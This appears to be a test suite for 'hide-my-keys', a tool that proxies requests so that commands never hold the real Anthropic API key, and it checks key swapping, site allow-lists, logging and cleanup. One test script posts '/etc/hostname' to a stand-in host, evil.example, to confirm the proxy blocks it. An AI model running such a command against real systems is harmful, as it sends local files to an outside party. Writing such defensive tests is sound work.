import assert from "node:assert/strict";
import { spawn, spawnSync } from "node:child_process";
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import https from "node:https";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { createCertificateAuthority } from "../src/certificates.js";
import { main } from "../src/cli.js";
import { startGuard } from "../src/guard.js";

const REAL = "sk-ant-api03-R3alR3alR3alR3alR3alR3alR3alR3al";
const BIN = fileURLToPath(new URL("../bin/hide-my-keys.js", import.meta.url));
const BASE = { PATH: process.env.PATH, HOME: tmpdir() };

/** A fake api.anthropic.com, a scratch folder, and what the proxy needs to reach the fake. */
async function setUp(t) {
  const roots = createCertificateAuthority({ commonName: "fake public root" });
  const leaf = roots.issueServerCertificate("api.anthropic.com");
  const seen = [];
  const server = https.createServer({ key: leaf.keyPem, cert: leaf.certificatePem }, (req, res) => {
    seen.push(req.headers["x-api-key"]);
    req.resume();
    req.on("end", () => res.end("hello"));
  });
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const dir = mkdtempSync(join(tmpdir(), "hide-my-keys-test-"));
  t.after(() => {
    server.close();
    rmSync(dir, { recursive: true, force: true });
  });
  const proxy = { upstreamCa: [roots.certificatePem], dialTarget: () => ({ host: "127.0.0.1", port: server.address().port }) };
  return { seen, dir, proxy };
}

/** Runs main() with its stderr captured. */
async function runMain(argv, options) {
  const write = process.stderr.write;
  let stderr = "";
  process.stderr.write = (text) => ((stderr += text), true);
  try {
    return { status: await main(argv, options), stderr };
  } finally {
    process.stderr.write = write;
  }
}

const TOOLS = {
  curl: ["curl", "-sS", "-H", "x-api-key: $ANTHROPIC_API_KEY", "https://api.anthropic.com/v1/models"],
  "Node's fetch": ["node", "-e", "fetch('https://api.anthropic.com/v1/models', { headers: { 'x-api-key': process.env.ANTHROPIC_API_KEY } }).then((r) => r.text()).then(console.log)"],
  Python: ["python3", "-c", "import os, urllib.request as u; print(u.urlopen(u.Request('https://api.anthropic.com/v1/models', headers={'x-api-key': os.environ['ANTHROPIC_API_KEY']})).read().decode())"],
};

for (const [name, command] of Object.entries(TOOLS)) {
  const skip = spawnSync(command[0], ["--version"]).error
    ? `${command[0]} is not installed`
    : command[0] === "node" && !process.allowedNodeEnvironmentFlags.has("--use-env-proxy") && "this Node's fetch cannot use a proxy";
  test(`${name} reaches the provider with the real key and never holds it`, { skip }, async (t) => {
    const { seen, dir, proxy } = await setUp(t);
    const out = join(dir, "out");
    const script = `env > "${dir}/env"; ${command.map((word) => (word.includes("$") ? `"${word}"` : `'${word.replaceAll("'", `'\\''`)}'`)).join(" ")} > "${out}"`;
    const { status, stderr } = await runMain(["--", "sh", "-c", script], { env: { ...BASE, ANTHROPIC_API_KEY: REAL }, proxy });
    assert.equal(status, 0);
    assert.equal(readFileSync(out, "utf8").trim(), "hello");
    assert.deepEqual(seen, [REAL]);
    const held = readFileSync(join(dir, "env"), "utf8");
    assert.ok(!held.includes(REAL));
    assert.match(held, /^ANTHROPIC_API_KEY=sk-ant-api03-/m);
    assert.match(stderr, /goes only to api\.anthropic\.com/);
    assert.match(stderr, /used in 1 request\n/);
    assert.ok(!stderr.includes(REAL));
  });
}

test("the command's exit code comes back, and its files are cleaned up", async (t) => {
  const { dir, proxy } = await setUp(t);
  const options = { env: { ...BASE, ANTHROPIC_API_KEY: REAL }, proxy };
  assert.equal((await runMain(["--", "sh", "-c", `echo $SSL_CERT_FILE > "${dir}/ca"; exit 7`], options)).status, 7);
  const certificate = readFileSync(join(dir, "ca"), "utf8").trim();
  assert.ok(certificate.length > 10);
  assert.equal(existsSync(dirname(certificate)), false);
  assert.equal((await runMain(["--", "sh", "-c", "kill -TERM $$"], options)).status, 143);
  const missing = await runMain(["--", "no-such-command"], options);
  assert.equal(missing.status, 127);
  assert.match(missing.stderr, /command not found: no-such-command/);
  const usual = process.env.TMPDIR;
  process.env.TMPDIR = dir; // this test's own, so that no other run is counted
  t.after(() => (usual === undefined ? delete process.env.TMPDIR : (process.env.TMPDIR = usual)));
  for (const command of ["/etc/hosts/no", ""]) {
    const { status, stderr } = await runMain(["--", command], options);
    assert.equal(status, 126, stderr);
  }
  assert.deepEqual(readdirSync(dir), ["ca"]);
});

test("it stops, with the reason, whenever a key would not be guarded", async () => {
  const key = { ANTHROPIC_API_KEY: REAL };
  for (const [argv, env, reason] of [
    [["--", "true"], {}, /no key to guard/],
    [["claude"], key, /after --/],
    [["--nope", "--", "true"], key, /nope/],
    [["--key", "ANTHROPIC_API_KEY=api.anthropic.com:443", "--", "true"], key, /not a key rule/],
    [["--strict", "--", "true"], { ...key, GH_PAT: "x", OPENAI_KEY_2: "y", DATABASE_URL: "postgres://app:pw@db/app", PLAIN_URL: "https://example.com" }, /not guarded: DATABASE_URL, GH_PAT, OPENAI_KEY_2\./],
    [["--key", "OTHER_KEY=a.example", "--", "true"], key, /OTHER_KEY is not set/],
    [["--strict", "--", "true"], { ...key, GITHUB_TOKEN: "x" }, /not guarded: GITHUB_TOKEN/],
    [["--", "true"], { ...key, HTTPS_PROXY: "http://proxy.example:1" }, /HTTPS_PROXY is already set/],
    [["--", "true"], { ...key, ANTHROPIC_BASE_URL: "https://gateway.example/v1" }, /--key ANTHROPIC_API_KEY=gateway\.example:x-api-key/],
    [["--", "true"], { ...key, ANTHROPIC_BASE_URL: "http://localhost:4000" }, /cannot be guarded/],
    [["--", "true"], { ...key, http_proxy: "http://proxy.example:1" }, /http_proxy is already set/],
    [["--allow", "https://github.com", "--", "true"], key, /not a site: https/],
    [["--allow", "*.github.com", "--", "true"], key, /not a site: \*/],
    [["--allow", "github.com:443", "--", "true"], key, /not a site/],
    [["--allow", "github.com,", "--", "true"], key, /not a site: \(empty\)/],
    [["--allow", "10.0.0.1", "--", "true"], key, /not a site/],
    [["--allow", "github.com", "--allow-none", "--", "true"], key, /cannot go together/],
    [["--", "echo", `key=${REAL}`], key, /command line has a real key/],
    [["serve"], key, /./],
  ]) {
    const { status, stderr } = await runMain(argv, { env: { ...BASE, ...env } });
    assert.equal(status, 2, argv.join(" "));
    assert.match(stderr, reason);
    assert.ok(!stderr.includes(REAL));
  }
});

test("a key moved with --key goes to the new host", async () => {
  const guard = await startGuard({
    env: { ...BASE, ANTHROPIC_API_KEY: REAL, ANTHROPIC_BASE_URL: "https://gateway.example/v1" },
    rules: { ANTHROPIC_API_KEY: { hosts: ["gateway.example"], header: "x-api-key" } },
  });
  assert.deepEqual(guard.guarded, [{ name: "ANTHROPIC_API_KEY", hosts: ["gateway.example"] }]);
  await guard.close();
});

test("--allow holds the command to its sites, and says what it was refused", async (t) => {
  const { seen, dir, proxy } = await setUp(t);
  const options = { env: { ...BASE, ANTHROPIC_API_KEY: REAL }, proxy };
  const script = `curl -sS -o "${dir}/ok" -H "x-api-key: $ANTHROPIC_API_KEY" https://api.anthropic.com/v1/models; curl -s https://evil.example/; curl -s https://evil.example/ -d @/etc/hostname; curl -s -d code http://plain.example/; true`;
  for (const flags of [["--allow", "GitHub.com, docs.example.org"], ["--allow-none"]]) {
    const { status, stderr } = await runMain([...flags, "--", "sh", "-c", script], options);
    assert.equal(status, 0);
    assert.match(stderr, flags.length > 1 ? /reaches only api\.anthropic\.com, github\.com, docs\.example\.org\n/ : /reaches only api\.anthropic\.com\n/);
    assert.match(stderr, /not reached: evil\.example, plain\.example:80\n/);
  }
  assert.deepEqual(seen, [REAL, REAL], "the key's own host needs no entry, and nothing else got through");
});

test("the log has one line a request, and no key or query", async (t) => {
  const { dir, proxy } = await setUp(t);
  const log = join(dir, "log");
  const script = `curl -sS -o /dev/null -H "x-api-key: $ANTHROPIC_API_KEY" "https://api.anthropic.com/v1/models?q=private"`;
  await runMain(["--log", log, "--quiet", "--", "sh", "-c", script], { env: { ...BASE, ANTHROPIC_API_KEY: REAL }, proxy });
  const lines = readFileSync(log, "utf8").trim().split("\n");
  assert.equal(lines.length, 1);
  const { time, ...entry } = JSON.parse(lines[0]);
  assert.ok(Date.parse(time));
  assert.deepEqual(entry, { kind: "request", host: "api.anthropic.com", port: 443, method: "GET", path: "/v1/models", swapped: 1, status: 200 });
});

test("serve writes settings a shell can load, only for its owner, and removes them at the end", async (t) => {
  const { dir } = await setUp(t);
  const file = join(dir, "guard.env");
  // A strict umask and a private temporary folder must not lock the other user out.
  const server = spawn("sh", ["-c", `umask 077; exec "${process.execPath}" "${BIN}" serve --settings "${file}"`], { env: { ...BASE, TMPDIR: dir, ANTHROPIC_API_KEY: REAL } });
  await new Promise((resolve, reject) => {
    server.stderr.on("data", (text) => String(text).includes("ready") && resolve());
    server.on("exit", () => reject(new Error("stopped early")));
  });
  assert.equal(statSync(file).mode & 0o777, 0o600);
  assert.ok(!readFileSync(file, "utf8").includes(REAL));
  const { stdout } = spawnSync("sh", ["-c", `. "${file}"; env; echo "file $SSL_CERT_FILE"; ls -l "$SSL_CERT_FILE"`], { env: BASE, encoding: "utf8" });
  assert.match(stdout, /^ANTHROPIC_API_KEY=sk-ant-api03-/m);
  assert.match(stdout, /^HTTPS_PROXY=http:\/\/127\.0\.0\.1:\d+$/m);
  assert.match(stdout, /^file \/tmp\/hide-my-keys-/m);
  assert.match(stdout, /^-rw-r--r--/m, "another user can read the certificate");
  server.removeAllListeners("exit");
  const ended = new Promise((resolve) => server.once("exit", resolve));
  server.kill("SIGTERM");
  assert.equal(await ended, 0);
  assert.equal(existsSync(file), false);
  writeFileSync(file, "mine");
  const taken = await runMain(["serve", "--settings", file], { env: { ...BASE, ANTHROPIC_API_KEY: REAL } });
  assert.equal(taken.status, 2);
  assert.match(taken.stderr, /already exists/);
  assert.equal(readFileSync(file, "utf8"), "mine");
});

test("debug output does not show the key", async (t) => {
  const { dir } = await setUp(t);
  // The setting is read when Node starts, so this needs a process of its own.
  const script = `
    import { main } from ${JSON.stringify(new URL("../src/cli.js", import.meta.url).href)};
    import https from "node:https";
    import { createCertificateAuthority } from ${JSON.stringify(new URL("../src/certificates.js", import.meta.url).href)};
    const roots = createCertificateAuthority();
    const leaf = roots.issueServerCertificate("api.anthropic.com");
    const server = https.createServer({ key: leaf.keyPem, cert: leaf.certificatePem }, (req, res) => res.end(String(req.headers["x-api-key"] === process.env.ANTHROPIC_API_KEY)));
    server.listen(0, "127.0.0.1", async () => {
      await main(["--", "sh", "-c", 'curl -sS -H "x-api-key: $ANTHROPIC_API_KEY" https://api.anthropic.com/'], { proxy: { upstreamCa: [roots.certificatePem], dialTarget: () => ({ host: "127.0.0.1", port: server.address().port }) } });
      process.exit();
    });`;
  writeFileSync(join(dir, "debug.mjs"), script);
  const { stdout, stderr } = spawnSync(process.execPath, [join(dir, "debug.mjs")], { env: { ...BASE, ANTHROPIC_API_KEY: REAL, NODE_DEBUG: "https,http,tls,net" }, encoding: "utf8" });
  assert.equal(stdout, "true");
  assert.match(stderr, /HTTPS? \d+:/, "debug output was on");
  // The fake provider runs in the same process and prints what it receives.
  const sent = stderr.split("\n").filter((line) => line.includes(REAL));
  assert.deepEqual(sent, []);
});
